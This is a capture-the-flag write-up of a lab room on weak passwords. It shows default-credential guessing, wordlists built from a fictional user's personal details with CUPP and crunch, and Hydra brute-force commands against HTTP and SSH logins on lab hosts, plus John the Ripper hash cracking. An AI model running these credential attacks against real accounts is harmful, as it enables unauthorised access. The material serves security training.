# Checkmate

## Room Information

This room focused entirely on poor password practices. Marco Bianchi had reused weak, predictable and pattern-based passwords across several internal services. The goal was to assess each service and exploit those password weaknesses one level at a time.

---

## Level 1 — Default Credentials

The first challenge pointed towards:

```text
firewall.thm:5001
```

So the first thing I did was add the target IP to my `/etc/hosts` file with the hostname:

```text
firewall.thm
```

The room clearly hinted that Marco had kept the default credentials. Instead of trying anything fancy, I started testing a few well-known default passwords with the `admin` username.

After trying a couple of common ones, one of them finally worked.

**Password**

```text
12345
```

Nice... first level cleared.

---

## Level 2 — Company Keywords

The next challenge was hosted on:

```text
jobs.thm:5002
```

I added another hostname in `/etc/hosts` pointing to the same IP.

The description mentioned that Marco liked using common company keywords as passwords. When I visited the employee portal, I noticed words like **Innovation**, **Excellence**, and several other company values everywhere.

Instead of overthinking it, I simply started trying those words.

Sure enough, the password turned out to be:

```text
excellence
```

---

## Level 3 — Personal Information

The next target was:

```text
social.thm:5003
```

Again, I added it to `/etc/hosts`.

This time the website hinted that I should use information gathered from the Jobs portal. That immediately made me think of generating a custom wordlist rather than using something generic.

### Downloading CUPP

```bash
git clone https://github.com/Mebus/cupp.git
```

Then I launched the interactive setup.

```bash
python3 cupp.py -i
```

It asked for Marco's details.

```text
First Name : Marco
Surname    : Bianchi
Nickname   : marky
Birthdate  : 14021995

Special Characters : Yes
Random Numbers     : Yes
Leet Mode          : Yes
```

Once the wordlist was ready, it was finally time to let Hydra do the boring work.

```bash
hydra -l marco -P marco.txt -f -V -t 4 social.thm http-post-form '/login:username=^USER^&password=^PASS^:F=Invalid' -s 5003
```

After a few hundred attempts Hydra finally found valid credentials.

```text
login    : marco
password : Bianchi2495
```

---

## Level 4 — Cracking the Profile Picture Hash

The next task explained that uploaded profile pictures were renamed using the **SHA256 hash of the original filename**.

Since this was a social media site, I downloaded Marco's profile picture hash, saved it as `hash.txt`, and let John the Ripper handle it.

```bash
john --format=raw-sha256 --incremental=alpha hash.txt
```

After waiting for a bit, John recovered the original filename.

```text
family
```

That was the answer for this level.

---

## Level 5 — Predictable Password Pattern

The final challenge involved SSH.

I went back to Marco's profile and noticed a recent post where he literally explained how he creates his passwords.

> I take a company keyword, capitalize it, then append the year like 2024 or any other number and an exclamation mark.

Well... thanks Marco 😄.

Now I already had a few company keywords from the previous challenges:

- Security
- Excellence
- Innovation
- Digital
- Cloud

The room also mentioned the password length was **13** characters.

I guessed the password would probably start with:

```text
Security20%%!
```

where the last two digits were unknown.

So I generated a targeted wordlist.

```bash
crunch 13 13 -t Security20%%! -o pass_macro.txt
```

Then I pointed Hydra towards SSH.

```bash
hydra -l marco -P pass_macro.txt 10.49.160.22 -t 4 ssh
```

There wasn't much waiting this time.

Hydra recovered the password:

```text
Security2024!
```

And that completed the room.

---

This room was actually pretty fun because every level built on a different bad password habit instead of relying on technical exploits. It was less about hacking software and more about understanding how predictable people can be when creating passwords.
